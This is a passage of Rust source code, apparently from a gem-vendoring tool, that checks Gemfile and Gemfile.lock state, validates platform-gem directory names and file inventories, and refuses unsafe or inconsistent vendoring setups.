    if let Some(platform) = crate::utils::purl::gem_platform_qualifier(purl) {
        if builds.is_empty() {
            return Err(refused(
                "platform_gem_unsupported",
                format!(
                    "`{name}@{version}` `platform={platform}` is the patch of one platform gem; the platform gems of a gem are vendored together, through the patch of the ruby gem they were built from, and only for a gem Gemfile.lock pins as platform gems. {}",
                    platform_gem_remedy(name)
                ),
            ));
        }
    }
    let dir_name = installed_path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    // Fail closed: only three dir names are legitimate here — the gem's own
    // `<name>-<version>` leaf (installed, or staged by
    // a server download), a literal `gem` staging dir, still
    // admitted for compatibility though fetch_gem no longer produces it, and
    // a `<name>-<version>-<platform>` precompiled build, which is judged
    // against the lock once it is read (below). Everything else is refused;
    // an allowlist (not a suffix match) means an unexpected install dir
    // name can never slip through into a vendored copy.
    let installed_as_dir = installed_path.is_dir();
    let platform_install = installed_as_dir
        && dir_name
            .strip_prefix(leaf.as_str())
            .and_then(|rest| rest.strip_prefix('-'))
            .is_some_and(|platform| !platform.is_empty());
    let not_portable = || {
        refused(
            "platform_gem_unsupported",
            format!(
                "installed dir `{dir_name}` is not the portable `{leaf}` gem (platform-specific or unexpected gem builds cannot be vendored portably). {}",
                    platform_gem_remedy(name)
            ),
        )
    };
    if installed_as_dir && dir_name != leaf && dir_name != "gem" && !platform_install {
        return Err(not_portable());
    }

    // ── project files ────────────────────────────────────────────────────
    if let Some((code, detail)) = gem_manifest_refusal(project_root).await {
        return Err(refused(code, detail));
    }
    let gemfile_path = project_root.join(GEMFILE);
    let gemfile_text = match read_regular_to_string(&gemfile_path).await {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            return Err(refused(
                "gemfile_missing",
                format!("no Gemfile at {}", gemfile_path.display()),
            ));
        }
        Err(e) => {
            return Err(refused(
                "gemfile_missing",
                format!("unreadable Gemfile: {e}"),
            ));
        }
    };
    let lock_path = project_root.join(GEMFILE_LOCK);
    let lock_text = match read_regular_to_string(&lock_path).await {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            return Err(refused(
                "vendor_lockfile_missing",
                format!(
                    "no Gemfile.lock at {} (the pair edit needs the lock)",
                    lock_path.display()
                ),
            ));
        }
        Err(e) => {
            return Err(refused(
                "vendor_lockfile_missing",
                format!("unreadable Gemfile.lock: {e}"),
            ));
        }
    };
    let (lock_eol, lock_text) = lock_lf_form(lock_text);
    // A version the lock doesn't resolve has no entry to move into a PATH
    // section: an expected skip (see [`gem_lock_refusals`]), decided before
    // the patch service is asked for anything.
    if !listed_specs(&lock_text).contains(&(name, version)) {
        return Err(refused(
            GEM_VERSION_NOT_LOCKED,
            version_not_locked_detail(name, version),
        ));
    }

    // ── a gem the project of a loaded manifest wires (#2904) ─────────────
    // Before the in-sync answer below as well: the block of an earlier run
    // beside the loaded project's is a second declaration, and is not
    // reported as vendored.
    if let Some(detail) =
        loaded_project_refusal(project_root, &gemfile_text, &lock_text, name, version).await
    {
        return Err(refused(GEM_LOADED_PROJECT_OWNS, detail));
    }

    // ── a gem the lock pins as precompiled platform gems ─────────────────
    // The lock decides what is vendored: the gem's own tree for the plain
    // `name (version)` entry, the patch service's prebuilds for
    // platform-suffixed ones (see the module docs). Decided here, before
    // the patch service is asked for anything.
    let locked = locked_gem(&crate::formats::gem::parse(&lock_text), name, version);
    if locked.platforms.is_empty() {
        // Locked for the ruby platform alone: the copy to vendor is the
        // ruby gem's tree, which a precompiled install is not (and whose
        // extensions bundler would never build from a `path:`).
        if platform_install {
            return Err(not_portable());
        }
    } else if let Some((code, detail)) = platform_lock_refusal(name, version, &locked, &lock_text) {
        return Err(refused(code, detail));
    }

    let local_stub = {
        let spec_src = installed_path
            .parent()
            .filter(|gems| gems.file_name().is_some_and(|n| n == "gems"))
            .and_then(Path::parent)
            .map(|home| home.join("specifications").join(format!("{leaf}.gemspec")));
        match spec_src {
            Some(p) => read_regular_to_string(&p).await.ok(),
            None => None,
        }
    };
    // Textual heuristic, deliberately fail-closed on a match: bundler skips
    // extension builds for path sources entirely, so a native gem would
    // install fine and then fail at `require` time with a missing `.so`.
    // Only the local stub is checked here (when present); the service stub is
    // re-checked in `gem_service_copy`, and a native gem emits no service stub
    // at all (the converter refuses it), so the service path also misses.
    // A gem locked as platform gems is vendored from prebuilds, which have
    // nothing to build: an installed ruby-platform copy of it (compiled on
    // this machine, beside the lock's platform gems) says nothing of them.
    if let Some(text) = local_stub.as_ref().filter(|_| locked.platforms.is_empty()) {
        if gemspec_declares_extensions(text) {
            return Err(refused(
                NATIVE_EXTENSIONS_UNSUPPORTED,
                format!(
                    "{leaf}.gemspec declares native extensions; bundler does not build extensions for path-sourced gems. {}",
                    native_extensions_remedy(name, !declaration_selects_source(&gemfile_text, name))
                ),
            ));
        }
    }

    // The idempotent hot path's tests (see `vendor_gem`): the pair edit
    // already wires this uuid's copy; the lock's CHECKSUMS entry is in the
    // bare path form (a stale registry line is refused, dry run or not); and
    // the committed copy — gemspec included — is intact.
    let remote_line = format!("  remote: {copy_rel}");
    let lock_wired =
        lock_text.split('\n').any(|l| l == remote_line) && gemfile_text.contains(&copy_rel);
    let mut copy_ok = false;
    let mut builds_kept = false;
    if lock_wired {
        if lock_checksum_in_sync(&lock_text, name, version, &locked.platforms) {
            // Probe the copy only once the lock is known to be wired (the
            // common fresh vendor has no copy to hash). Invalid-stub heal: a
            // project vendored before the stub check carries a defective
            // SERVED stub on disk, so EXISTS is not enough — an
            // on-disk stub that fails the required-attribute bar routes into
            // the artifact rebuild (which re-materialises a valid stub)
            // instead of the silent `already_vendored` no-op. The stub read
            // runs second so a hash mismatch short-circuits it.
            copy_ok = match locked.platforms.as_slice() {
                [] => {
                    let held = files_beside_stub(&record.files, name);
                    let tree_ok = match held.is_empty() && !record.files.is_empty() {
                        // The patch names the stub's path alone, so no file
                        // of the copy is left to hash: the ledger's
                        // inventory vouches for the copy, or nothing does.
                        true => {
                            let inventory = recorded_copy(project_root, &record.uuid, &copy_rel)
                                .await
                                .and_then(|entry| entry.artifact.file_inventory);
                            match inventory {
                                Some(inventory) => {
                                    super::verify::verify_dir_inventory(&copy_dir, &inventory, None)
                                        .await
                                        .is_ok()
                                }
                                None => false,
                            }
                        }
                        false => copy_matches_after_hashes(&copy_dir, &held).await,
                    };
                    tree_ok && stub_gemspec_valid(&copy_dir, name).await
                }
                platforms => {
                    let recorded = recorded_copy(project_root, &record.uuid, &copy_rel).await;
                    let inventory = recorded
                        .as_ref()
                        .and_then(|entry| entry.artifact.file_inventory.as_ref());
                    match locked_builds(platforms, builds) {
                        // A patch for every locked platform is at hand:
                        // the copy is in sync when it was built from
                        // exactly those patches.
                        Some(patches) => {
                            let same = recorded.as_ref().is_some_and(|entry| {
                                entry.gem_builds.len() == patches.len()
                                    && patches.iter().all(|patch| {
                                        entry.gem_builds.iter().any(|built| {
                                            built.platform == patch.platform
                                                && built.uuid == patch.record.uuid
                                        })
                                    })
                            });
                            let trees: Vec<(&str, &HashMap<String, PatchFileInfo>)> = patches
                                .iter()
                                .map(|patch| (patch.platform, &patch.record.files))
                                .collect();
                            same && platform_copy_intact(&copy_dir, name, &trees, inventory).await
                        }
                        // Not so: the copy is judged by what the ledger
                        // records for it (the patch each tree was built
                        // from; the one patch of an earlier development
                        // build's entry), and stays in force while it
                        // still matches. Nothing here could rebuild it.
                        None => {
                            let trees: Option<Vec<(&str, &HashMap<String, PatchFileInfo>)>> =
                                recorded.as_ref().and_then(|entry| {
                                    platforms
                                        .iter()
                                        .map(|platform| recorded_tree(entry, record, platform))
                                        .collect()
                                });
                            builds_kept = match trees {
                                Some(trees) => {
                                    platform_copy_intact(&copy_dir, name, &trees, inventory).await
                                }
                                None => false,
                            };
                            builds_kept
                        }
                    }
                }
            };
        } else {
            // Wired everywhere EXCEPT the lock's CHECKSUMS entry, which still
            // carries the registry form — a lock wired by a pre-CHECKSUMS-aware
            // socket-patch. Bundler never repairs this itself (spike G4: install,
            // frozen install and `bundle lock` all silently preserve a stale
            // token), and we cannot strip it here: this run records no ledger
            // entry, so a revert would put back everything EXCEPT the token —
            // leaving a bare CHECKSUMS entry on a registry-sourced gem, which
            // hard-fails frozen installs (exit 16). Refuse with the repair path
            // instead of the generic "already carries `path:`" Gemfile refusal.
            return Err(refused(
                "vendor_stale_lock_checksum",
                format!(
                    "Gemfile.lock already wires `{name}` to {copy_rel} but its CHECKSUMS entry is not bundler's bare path-gem form (an earlier socket-patch left the registry line in place); {remedy} to repair {purl}",
                    remedy = super::common::REVERT_ALL_AND_REVENDOR,
                ),
            ));
        }
    }
    // ── prebuilt trees git would not commit ──────────────────────────────
    // Short of the in-sync no-op, this run (or the wet run a dry run
    // previews) writes prebuilt binaries under the uuid dir. A rule that
    // ignores the dir itself (`.socket/`) cannot be overridden from inside
    // it, so the commit would drop the trees the lock names: refused here,
    // dry run or not, before anything is downloaded. Rules that ignore
    // single files are for [`keep_copy_committable`], once the trees are
    // known. (A gem vendored as its own tree is asked the same in
    // [`vendor_gem_builds`], once a gem committed as its archive for a
    // Bazel hub, which has a check of its own, is out of the way.)
    let in_sync = lock_wired && copy_ok;
    if !locked.platforms.is_empty() && !in_sync {
        if let Some((code, detail)) =
            super::npm_dir::ignored_root_refusal(project_root, &uuid_dir_rel).await
        {
            return Err(refused(code, detail));
        }
    }
    Ok(GemPrelude {
        name: name.to_string(),
        version: version.to_string(),
        copy_rel,
        uuid_dir,
        copy_dir,
        gemfile_path,
        gemfile_text,
        lock_path,
        lock_text,
        lock_eol,
        lock_wired,
        copy_ok,
        platforms: locked.platforms,
        builds_kept,
    })
}

/// The patch at hand for each of `platforms` (the lock's, in lock order),
/// or `None` when one of them has none among `builds`.
fn locked_builds<'b>(
    platforms: &[String],
    builds: &'b [GemBuildPatch<'b>],
) -> Option<Vec<GemBuildPatch<'b>>> {
    platforms
        .iter()
        .map(|platform| builds.iter().copied().find(|b| b.platform == platform))
        .collect()
}

/// The platform `platform`'s tree of the copy `entry` records and the
/// patched files it is held to: the files of the patch the ledger says the
/// tree was built from, or, for an entry an earlier development build
/// wrote (it names platforms and no patch of their own), the files of the
/// one patch `record` the whole copy came with. `None` when the entry
/// records no tree for that platform.
fn recorded_tree<'e>(
    entry: &'e VendorEntry,
    record: &'e PatchRecord,
    platform: &'e str,
) -> Option<(&'e str, &'e HashMap<String, PatchFileInfo>)> {
    if entry.gem_builds.is_empty() {
        return entry
            .gem_platforms
            .iter()
            .any(|p| p == platform)
            .then_some((platform, &record.files));
    }
    let built = entry.gem_builds.iter().find(|b| b.platform == platform)?;
    Some((platform, &built.record.as_ref()?.files))
}

/// The oldest bundler whose lock is wired to a directory of prebuilt
/// platform gems: the oldest one the layout is run against (the gate of the
/// real-bundler capstone in the CLI's `e2e_vendor_gem_build` suite, which
/// frozen-installs it on 2.3 up to 4.x). Whether an older bundler locks
/// one spec per platform for such a directory and loads the tree of the
/// running platform is not known, so its lock is left alone.
const PLATFORM_LAYOUT_MIN_BUNDLER: (u32, u32) = (2, 3);

/// Why a gem the lock pins as platform gems cannot be vendored from
/// prebuilds, when the lock alone says so: it also locks the plain
/// `name (version)` entry — the ruby platform, which no prebuilt tree
/// serves and whose extensions bundler never builds for a `path:` gem —
/// one of its platforms is no directory name, or the bundler that wrote
/// the lock (`BUNDLED WITH`) is unknown or older than
/// [`PLATFORM_LAYOUT_MIN_BUNDLER`]. `None` for a gem the lock does not pin
/// as platform gems.
fn platform_lock_refusal(
    name: &str,
    version: &str,
    locked: &LockedGem,
    lock_text: &str,
) -> Option<(&'static str, String)> {
    if locked.platforms.is_empty() {
        return None;
    }
    if locked.plain {
        let entries: Vec<String> = locked
            .platforms
            .iter()
            .map(|platform| format!("`{name} ({version}-{platform})`"))
            .collect();
        return Some((
            "platform_gem_unsupported",
            format!(
                "{GEMFILE_LOCK} locks `{name} ({version})` (the ruby platform) beside the platform gems {}: a vendored directory of prebuilt platform gems has nothing for the ruby platform, and bundler never builds a `path:` gem's extensions. {}",
                entries.join(", "),
                plain_entry_remedy(name, &locked.platforms, lock_text)
            ),
        ));
    }
    // SECURITY: each platform names a directory under the copy dir.
    if let Some(unsafe_platform) = locked.platforms.iter().find(|p| !is_platform_dir_name(p)) {
        return Some((
            "unsafe_coordinates",
            format!("unsafe gem platform `{unsafe_platform}` for `{name}` @ `{version}`"),
        ));
    }
    let (major, minor) = PLATFORM_LAYOUT_MIN_BUNDLER;
    let written_by = match crate::formats::gem::hosted::bundled_with_version(lock_text) {
        Some((bundler, _)) if bundler >= PLATFORM_LAYOUT_MIN_BUNDLER => return None,
        Some((_, written)) => format!("was written by Bundler {written}"),
        None => "does not say which Bundler wrote it (no `BUNDLED WITH`)".to_string(),
    };
    Some((
        "platform_gem_unsupported",
        format!(
            "{GEMFILE_LOCK} locks `{name}` as precompiled platform gems and {written_by}: a vendored directory of prebuilt platform gems needs Bundler {major}.{minor} or later, the oldest it is verified on. Re-lock with Bundler {major}.{minor} or later (`bundle update --bundler`) to vendor {name}"
        ),
    ))
}

/// How to drop the plain `name (version)` entry of the gem `name`, whose
/// platform builds are `builds`, from the lock `lock_text` (#2284). Bundler
/// keeps that entry for `ruby` and for every other locked platform that
/// none of the builds serves, so `bundle lock --remove-platform ruby` alone
/// clears it only when `ruby` is the one such platform. The remedy names
/// each of them, and none when the lock shows none (no `PLATFORMS`). When a
/// locked platform or a build is one [`crate::formats::gem::platform`]
/// cannot read, it says that such a platform may keep the entry as well.
///
/// SECURITY: `PLATFORMS` is a committed, tamper-able section and the
/// remedy is a command the user copies, so only a platform in the plain
/// gem-token charset that does not start like an option is printed.
fn plain_entry_remedy(name: &str, builds: &[String], lock_text: &str) -> String {
    let printable = |platform: &&str| {
        is_platform_dir_name(platform) && platform.starts_with(|c: char| c.is_ascii_alphanumeric())
    };
    let all = crate::formats::gem::locked_platforms(lock_text);
    let locked: Vec<&str> = all.iter().copied().filter(printable).collect();
    let unserved = crate::formats::gem::platform::unserved_platforms(&locked, builds);
    let complete = unserved.complete && locked.len() == all.len();
    let remedy = match unserved.platforms.as_slice() {
        [] => format!("Bundler keeps that entry for a locked platform that none of those builds serves. Remove that platform from the lock (`bundle lock --remove-platform <platform>`) to vendor {name}"),
        ["ruby"] => format!("Remove the ruby platform from the lock (`bundle lock --remove-platform ruby`) to vendor {name}"),
        [platform] => format!("Bundler keeps that entry for the locked platform `{platform}`, which none of those builds serves. Remove it from the lock, if the project is not installed there (`bundle lock --remove-platform {platform}`), to vendor {name}"),
        platforms => {
            let named: Vec<String> = platforms.iter().map(|p| format!("`{p}`")).collect();
            format!(
                "Bundler keeps that entry for each locked platform that none of those builds serves: {}. Remove each of them from the lock, if the project is not installed there (`bundle lock --remove-platform {}`), to vendor {name}",
                named.join(", "),
                platforms.join(" ")
            )
        }
    };
    match complete || unserved.platforms.is_empty() {
        true => remedy,
        false => format!("{remedy}. If the plain entry stays, another locked platform keeps it as well: remove that one the same way"),
    }
}

/// The [`platform_lock_refusal`]s of [`gem_lock_refusals`].
pub async fn gem_platform_lock_refusals(
    project_root: &Path,
    purls: &[&str],
) -> Vec<(String, (&'static str, String))> {
    let mut refusals = gem_lock_refusals(project_root, purls).await;
    refusals.retain(|(_, (code, _))| {
        *code != GEM_VERSION_NOT_LOCKED && *code != GEM_LOADED_PROJECT_OWNS
    });
    refusals
}

/// Whether a gem platform may name a directory under the vendored dir: one
/// safe path segment in the plain gem-token charset. The platforms of a
/// lock entry and of a ledger entry both come from committed, tamper-able
/// files.
pub(super) fn is_platform_dir_name(platform: &str) -> bool {
    is_safe_single_segment(platform) && is_plain_gem_token(platform)
}

/// The files of a patch that a vendored tree of the gem `name` is held to:
/// `files` without the one at the stub gemspec's path, `<name>.gemspec` at
/// the root of the tree. A gem may ship a gemspec of that name, and a patch
/// may name it (one that fixes the gem's file permissions names every file
/// it ships), but the vendored tree carries the stub there instead: bundler
/// evaluates that file of a path source. The archive the tree is unpacked
/// from is held to every file of the patch before the stub is written
/// ([`gem_service_copy`], [`stage_platform_builds`]); afterwards the stub's
/// own bytes are for [`stub_gemspec_valid`] and the ledger's inventory.
/// The path is matched exactly, as the gem's name spells it.
pub(super) fn files_beside_stub<'f>(
    files: &'f HashMap<String, PatchFileInfo>,
    name: &str,
) -> std::borrow::Cow<'f, HashMap<String, PatchFileInfo>> {
    // A name that is no plain gem token (one with a `/` would name a file
    // below the root) names no stub: nothing is left out.
    let is_stub = |key: &str| {
        is_plain_gem_token(name) && normalize_file_path(key).strip_suffix(".gemspec") == Some(name)
    };
    match files.keys().any(|key| is_stub(key)) {
        false => std::borrow::Cow::Borrowed(files),
        true => std::borrow::Cow::Owned(
            files
                .iter()
                .filter(|(key, _)| !is_stub(key))
                .map(|(key, info)| (key.clone(), info.clone()))
                .collect(),
        ),
    }
}

/// Whether `tree` holds the stub gemspec of the gem `name`
/// (`<name>.gemspec`, which a path source needs) with the attributes
/// bundler requires of one.
async fn stub_gemspec_valid(tree: &Path, name: &str) -> bool {
    match read_regular_to_string(&tree.join(format!("{name}.gemspec"))).await {
        Ok(text) => gemspec_missing_required_attrs(&text).is_empty(),
        Err(_) => false,
    }
}

/// The ledger entry of the copy at `copy_rel` of the patch `uuid`: its
/// file inventory is what vouches for the bytes of its platform trees once
/// they are vendored (see [`verify_platform_tree`]), and its
/// [`VendorEntry::gem_builds`] say which patch each tree was built from.
/// `None` when the ledger has no entry for that copy or cannot be read.
///
/// [`verify_platform_tree`]: super::verify::verify_platform_tree
async fn recorded_copy(project_root: &Path, uuid: &str, copy_rel: &str) -> Option<VendorEntry> {
    let state = super::state::load_state_shared(project_root).await.ok()?;
    state
        .entries
        .values()
        .find(|e| {
            e.ecosystem == "gem" && e.uuid == uuid && e.artifact.path.replace('\\', "/") == copy_rel
        })
        .cloned()
}

/// The in-sync test of a copy vendored as platform gems: the tree of every
/// locked platform (`trees`: the platform and the patched files of the
/// patch its tree is of) is there, passes
/// [`super::verify::verify_platform_tree`] (every file of it is the one
/// the ledger's `inventory` of the copy records; without an inventory it
/// must hold a patched file) and has a valid stub gemspec. With an
/// inventory, the copy as a whole must also match it, as `vendor --check`
/// requires: a file outside every locked tree (at the copy root, or the
/// tree of a platform the lock does not name) is not in sync.
async fn platform_copy_intact(
    copy_dir: &Path,
    name: &str,
    trees: &[(&str, &HashMap<String, PatchFileInfo>)],
    inventory: Option<&std::collections::BTreeMap<String, String>>,
) -> bool {
    for (platform, files) in trees {
        let tree = copy_dir.join(platform);
        let voucher = super::verify::TreeVoucher::Ledger(inventory);
        let files = files_beside_stub(files, name);
        if super::verify::verify_platform_tree(&tree, &files, voucher)
            .await
            .is_err()
            || !stub_gemspec_valid(&tree, name).await
        {
            return false;
        }
    }
    match inventory {
        Some(inventory) => super::verify::verify_dir_inventory(copy_dir, inventory, None)
            .await
            .is_ok(),
        None => true,
    }
}

/// A fresh wet vendor's pure edits, computed before any download or write:
/// the Gemfile declaration plan (refused when not editable) and the
/// Gemfile.lock surgery (a failed `Done` when the lock's shape defeats it).
fn gem_edits(
    purl: &str,
    prelude: &GemPrelude,
) -> Result<(GemfilePlan, LockEdit), Box<VendorOutcome>> {
    let (name, version) = (prelude.name.as_str(), prelude.version.as_str());
    // ── a lock the edit cannot be written back into (#1808) ──────────────
    // Checked first: no Gemfile fix makes such a lock editable.
    if prelude.lock_eol == LineEndings::Mixed {
        return Err(Box::new(done(
            failed_result(
                purl,
                &prelude.copy_dir,
                "failed to edit Gemfile.lock: it mixes CRLF and LF line endings, so there is no one line ending to write the edit back in (normalize the file, e.g. re-run `bundle lock`, first)".to_string(),
            ),
            None,
            Vec::new(),
        )));
    }
    // ── Gemfile edit plan (refusals before any write) ────────────────────
    let plan = match plan_gemfile_wiring(
        &prelude.gemfile_text,
        &prelude.lock_text,
        name,
        version,
        &prelude.copy_rel,
    ) {
        Ok(p) => p,
        Err(detail) => return Err(Box::new(refused(GEMFILE_DECLARATION_NOT_EDITABLE, detail))),
    };
    // ── gemspec development dependency (#985) ────────────────────────────
    let project_root = prelude.gemfile_path.parent().unwrap_or(Path::new("."));
    if let Some(detail) = gemspec_merge_refusal(
        project_root,
        &plan,
        &prelude.gemfile_text,
        &prelude.lock_text,
        name,
        version,
    ) {
        return Err(Box::new(refused(GEMFILE_DECLARATION_NOT_EDITABLE, detail)));
    }
    // ── Gemfile.lock edit (pure text surgery, computed before any write) ──
    // A lock-shape failure therefore costs no download / copy / patch and no
    // Gemfile write.
    let lock_edit = edit_lock(&prelude.lock_text, name, version, &prelude.copy_rel).and_then(
        |edit| match edit.platforms == prelude.platforms {
            true => Ok(edit),
            // The copy holds one prebuild per platform the lock resolves
            // the gem for, and the edit moves the entries of one section:
            // an entry it leaves behind (in a GIT or foreign PATH section)
            // would have a tree and no spec in the vendored section.
            false => Err(format!(
                "Gemfile.lock lists platform entries of `{name} ({version})` outside the one section the edit moves"
            )),
        },
    );
    let lock_edit = match lock_edit {
        Ok(edit) => edit,
        Err(e) => {
            return Err(Box::new(done(
                failed_result(
                    purl,
                    &prelude.copy_dir,
                    format!("failed to edit Gemfile.lock: {e}"),
                ),
                None,
                Vec::new(),
            )));
        }
    };
    Ok((plan, lock_edit))
}

/// The archive download [`vendor_gem`] — a wet run with the service
/// enabled — makes for `record`: past every refusal it raises first
/// ([`gem_prelude`], [`gem_edits`]) and not answered by the in-sync hot
/// path. The vendor loop's download plan consults this; the `.gem`'s
/// `gem-stub-gemspec` secondary rides the same planned download. `None`
/// for a gem the lock pins as platform gems: each platform's tree comes
/// from that platform's own patch ([`stage_platform_builds`]), and the
/// ruby gem of the patch it is vendored through is never downloaded.
pub(crate) async fn service_preflight(
    purl: &str,
    installed_path: &Path,
    project_root: &Path,
    record: &PatchRecord,
) -> Option<crate::api::client::PlannedDownload> {
    let prelude = gem_prelude(purl, installed_path, project_root, record, &[])
        .await
        .ok()?;
    if let Some(planned) = bazel::preflight(purl, &prelude, project_root, record).await {
        return planned;
    }
    let asks = match prelude.lock_wired {
        true => !prelude.copy_ok,
        false => gem_edits(purl, &prelude).is_ok(),
    };
    (asks && prelude.platforms.is_empty()).then(|| {
        // `gem_service_copy` fetches the stub gemspec right after the `.gem`,
        // and extracts the `.gem`'s data.tar.gz into the copy dir's stage.
        crate::api::client::PlannedDownload {
            secondary: Some(GEM_STUB_ARTIFACT_KIND.to_string()),
            stage: Some(super::prestage::PrestageRecipe::extract(
                project_root,
                &prelude.copy_dir,
                extract_gem_data,
            )),
            ..crate::api::client::PlannedDownload::archive(record.uuid.clone())
        }
    })
}

#[allow(clippy::too_many_arguments)]
pub async fn vendor_gem<'a>(
    purl: &str,
    installed_dir: impl Into<PackageSource<'a>>,
    project_root: &Path,
    record: &PatchRecord,
    sources: &PatchSources<'_>,
    vendored_at: &str,
    dry_run: bool,
    force: bool,
    service: Option<&VendorServiceConfig>,
) -> VendorOutcome {
    vendor_gem_builds(
        purl,
        installed_dir,
        project_root,
        record,
        &[],
        sources,
        vendored_at,
        dry_run,
        force,
        service,
    )
    .await
}

/// [`vendor_gem`] with the patches of the gem's platform gems (`builds`):
/// for a gem the lock pins as precompiled platform gems, `record` is the
/// patch of its ruby gem (the fix's source patch, whose uuid names the
/// vendored dir) and each locked platform's tree is built from that
/// platform's own patch in `builds` (module docs). A patch of a platform
/// the lock does not name is not used. For a gem the lock pins as its
/// ruby-platform gem alone, `builds` plays no part.
#[allow(clippy::too_many_arguments)]
pub async fn vendor_gem_builds<'a>(
    purl: &str,
    installed_dir: impl Into<PackageSource<'a>>,
    project_root: &Path,
    record: &PatchRecord,
    builds: &[GemBuildPatch<'_>],
    sources: &PatchSources<'_>,
    vendored_at: &str,
    dry_run: bool,
    force: bool,
    service: Option<&VendorServiceConfig>,
) -> VendorOutcome {
    let mut outcome = wire_gem_builds(
        purl,
        installed_dir.into(),
        project_root,
        record,
        builds,
        sources,
        vendored_at,
        dry_run,
        force,
        service,
    )
    .await;
    // Another lock resolved from the same Gemfile is not written: say
    // which one does not name the vendored copy yet (#2715), a lock still
    // on the patch's hosted source after a takeover included (#2923).
    if let VendorOutcome::Done {
        result, warnings, ..
    } = &mut outcome
    {
        if result.success {
            let step = Step::Wired {
                written: !dry_run,
                on: PatchSource::VendoredCopy,
            };
            warnings.extend(other_lock_warnings(project_root, &record.uuid, step).await);
        }
    }
    outcome
}

/// The [`VENDORED_CODE`](crate::crawlers::gem_other_locks::VENDORED_CODE)
/// warnings for the patch `uuid`: one per other lock resolved from the
/// project's manifest that is out of step with it.
async fn other_lock_warnings(project_root: &Path, uuid: &str, step: Step) -> Vec<VendorWarning> {
    use crate::crawlers::gem_other_locks::{details, VENDORED_CODE};
    details(project_root, &[uuid], step)
        .await
        .into_iter()
        .map(|detail| VendorWarning::new(VENDORED_CODE, detail))
        .collect()
}

/// [`vendor_gem_builds`] without its look at the project's other locks.
#[allow(clippy::too_many_arguments)]
async fn wire_gem_builds(
    purl: &str,
    installed_dir: PackageSource<'_>,
    project_root: &Path,
    record: &PatchRecord,
    builds: &[GemBuildPatch<'_>],
    _sources: &PatchSources<'_>,
    vendored_at: &str,
    dry_run: bool,
    _force: bool,
    service: Option<&VendorServiceConfig>,
) -> VendorOutcome {
    let prelude = match gem_prelude(purl, installed_dir.path(), project_root, record, builds).await
    {
        Ok(prelude) => prelude,
        Err(outcome) => return outcome,
    };
    // A gem whose lock a Bazel hub reads is committed as its archive.
    let for_hub = bazel::vendor(
        purl,
        &prelude,
        project_root,
        record,
        vendored_at,
        dry_run,
        service,
    );
    if let Some(outcome) = for_hub.await {
        return outcome;
    }
    let GemPrelude {
        name,
        version,
        copy_rel,
        uuid_dir,
        copy_dir,
        gemfile_path,
        gemfile_text,
        lock_path,
        lock_text: _,
        lock_eol,
        lock_wired,
        copy_ok,
        platforms,
        builds_kept,
    } = &prelude;
    let (name, version) = (name.as_str(), version.as_str());
    let (copy_rel, uuid_dir, copy_dir) =
        (copy_rel.as_str(), uuid_dir.as_path(), copy_dir.as_path());
    let (lock_wired, copy_ok) = (*lock_wired, *copy_ok);

    // ── a copy git would not commit ───────────────────────────────────────
    // The check `gem_prelude` makes for platform gems, for a gem vendored
    // as its own tree (#2348): short of the in-sync no-op, a rule that
    // ignores the uuid dir itself refuses the gem, dry run or not, before
    // anything is downloaded.
    if platforms.is_empty() && !(lock_wired && copy_ok) {
        let uuid_dir_rel = copy_rel.rsplit_once('/').map_or(copy_rel, |(dir, _)| dir);
        if let Some((code, detail)) =
            super::npm_dir::ignored_root_refusal(project_root, uuid_dir_rel).await
        {
            return refused(code, detail);
        }
    }

    // ── idempotent hot path ──────────────────────────────────────────────
    // Copy (incl. the gemspec) already carries every afterHash and both files
    // already reference the uuid path → touch nothing. `entry` stays `None`:
    // the first run's ledger entry holds the only copy of the pre-vendor
    // originals.
    if lock_wired {
        if copy_ok {
            // The uuid dir's `.gitignore` / `.gitattributes` are not part
            // of the copy: one that was deleted (or never written, by a
            // release that gave a gem's own tree none) is put back, or a
            // project rule (`*.so`, `.rspec`) drops files of the copy from
            // the next commit.
            let mut warnings: Vec<VendorWarning> = Vec::new();
            if !dry_run {
                match restore_uuid_metadata(uuid_dir).await {
                    // The pair was missing or changed, and the project has
                    // two files to commit from a run that vendored nothing:
                    // the run says so (#2471).
                    Ok(true) => {
                        let uuid_dir_rel =
                            copy_rel.rsplit_once('/').map_or(copy_rel, |(dir, _)| dir);
                        warnings.push(VendorWarning::new(
                            super::GIT_METADATA_WRITTEN,
                            super::git_metadata_written_detail(
                                uuid_dir_rel,
                                &format!("{name}@{version}"),
                            ),
                        ));
                        // A copy of the gem's own tree that an earlier
                        // release vendored may still hold a `.gitignore`
                        // the gem ships, which the pair does not override.
                        // Said once, with the run that writes the pair.
                        if platforms.is_empty() {
                            if let Some(warning) =
                                shipped_rules_warning(project_root, copy_rel).await
                            {
                                warnings.push(warning);
                            }
                        }
                    }
                    Ok(false) => {}
                    Err(e) => warnings.push(VendorWarning::new(
                        super::npm_dir::GITIGNORE_UNCHECKED,
                        super::npm_dir::gitignore_unchecked_detail(
                            copy_rel,
                            &format!("cannot write the vendored dir's git metadata: {e}"),
                        ),
                    )),
                }
            }
            // A `.gitattributes` the gem ships that an earlier release
            // left as shipped still converts files of the copy (#2483).
            warnings.extend(
                shipped_attributes_warning(copy_dir, copy_rel, platforms, builds, &record.files)
                    .await,
            );
            if *builds_kept {
                let missing: Vec<String> = platforms
                    .iter()
                    .filter(|platform| !builds.iter().any(|b| b.platform == *platform))
                    .map(|platform| format!("`{platform}`"))
                    .collect();
                warnings.push(VendorWarning::new(
                    BUILDS_KEPT,
                    format!(
                        "{name}@{version} stays vendored as it is at {copy_rel}: no patch of \
                         this fix is available for {} now, and the committed platform gems \
                         still match what they were vendored from. A later run brings the copy \
                         up to date once every locked platform has a patch",
                        missing.join(", ")
                    ),
                ));
            }
            return done(
                already_patched_result(purl, copy_dir, &files_beside_stub(&record.files, name)),
                None,
                warnings,
            );
        }
        // Wired (Gemfile + lock + CHECKSUMS) but the committed copy is
        // missing/stale: rebuild the ARTIFACT only — the pair edit is
        // already correct and the full path would re-record the live
        // vendored fragments as `original`, breaking a later --revert.
        // Service-preferred like the full path (an auto-fetched gem has no
        // local stub to rebuild from — only the service can). The rebuild
        // is staged: a failure must leave the previous (drifted-but-
        // buildable) copy and the live pair edit exactly as they were,
        // never a deleted uuid dir under a still-pointing `path:`.
        if !dry_run {
            if let Some(refusal) = service_offline_conflict(service) {
                return refusal;
            }
            let mut warnings: Vec<VendorWarning> = Vec::new();
            let (result, built) = match materialise_patched_copy(
                purl,
                copy_dir,
                uuid_dir,
                name,
                platforms,
                builds,
                record,
